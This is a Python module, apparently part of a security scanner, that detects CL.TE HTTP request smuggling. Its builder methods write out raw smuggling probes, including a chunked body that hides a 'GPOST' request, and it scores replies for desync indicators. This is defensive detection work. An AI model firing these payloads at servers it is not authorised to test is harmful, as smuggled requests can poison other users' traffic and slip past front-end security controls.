"""
CL.TE Detection Module.

Detects Content-Length vs Transfer-Encoding smuggling.

Front-end uses Content-Length, Back-end uses Transfer-Encoding.

Author: V-8 Security Research Team
"""

import asyncio
import logging
from dataclasses import dataclass
from typing import Optional, Tuple

logger = logging.getLogger(__name__)


@dataclass
class CLTEResult:
    """CL.TE detection result."""
    is_vulnerable: bool
    confidence: float
    timing_diff: float
    evidence: str


class CLTEDetector:
    """
    CL.TE Smuggling Detector.
    
    Detection Strategy:
    1. Send request where CL says body is short
    2. But body includes chunked encoding with embedded request
    3. Front-end forwards based on CL
    4. Back-end processes chunked, sees embedded request
    5. Embedded request poisons next legit request
    """
    
    def __init__(self, timeout: float = 10.0):
        self.timeout = timeout
    
    def build_probe(self, host: str, path: str = "/") -> bytes:
        """Build CL.TE probe request."""
        return (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 6\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"\r\n"
            f"0\r\n"
            f"\r\n"
            f"G"
        ).encode()
    
    def build_timing_probe(self, host: str, path: str = "/") -> bytes:
        """Build CL.TE timing-based probe."""
        # This probe causes the back-end to wait for data
        # because it thinks there's another request coming
        smuggled = (
            f"GPOST {path} HTTP/1.1\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 10\r\n"
            f"\r\n"
            f"x=1"
        )
        
        chunk_size = hex(len(smuggled))[2:]
        
        return (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 4\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"\r\n"
            f"{chunk_size}\r\n"
            f"{smuggled}\r\n"
            f"0\r\n"
            f"\r\n"
        ).encode()
    
    def analyze_response(
        self,
        follow_up_response: bytes,
        follow_up_time: float,
        baseline_time: float
    ) -> CLTEResult:
        """Analyze follow-up response for indicators."""
        timing_diff = follow_up_time - baseline_time
        
        # Indicators
        indicators = []
        confidence = 0.0
        
        # Timing analysis
        if timing_diff > 5.0:
            indicators.append(f"Timeout: {timing_diff:.1f}s delay")
            confidence += 0.4
        
        # Error responses indicating poisoned request
        if b"400 Bad Request" in follow_up_response:
            indicators.append("400 Bad Request")
            confidence += 0.3
        
        if b"GPOST" in follow_up_response:
            indicators.append("Smuggled prefix echoed")
            confidence += 0.5
        
        if b"405 Method Not Allowed" in follow_up_response:
            indicators.append("405 Method Not Allowed")
            confidence += 0.3
        
        is_vulnerable = confidence >= 0.5
        evidence = "; ".join(indicators) if indicators else "No indicators"
        
        return CLTEResult(
            is_vulnerable=is_vulnerable,
            confidence=min(confidence, 1.0),
            timing_diff=timing_diff,
            evidence=evidence,
        )


__all__ = ['CLTEDetector', 'CLTEResult']
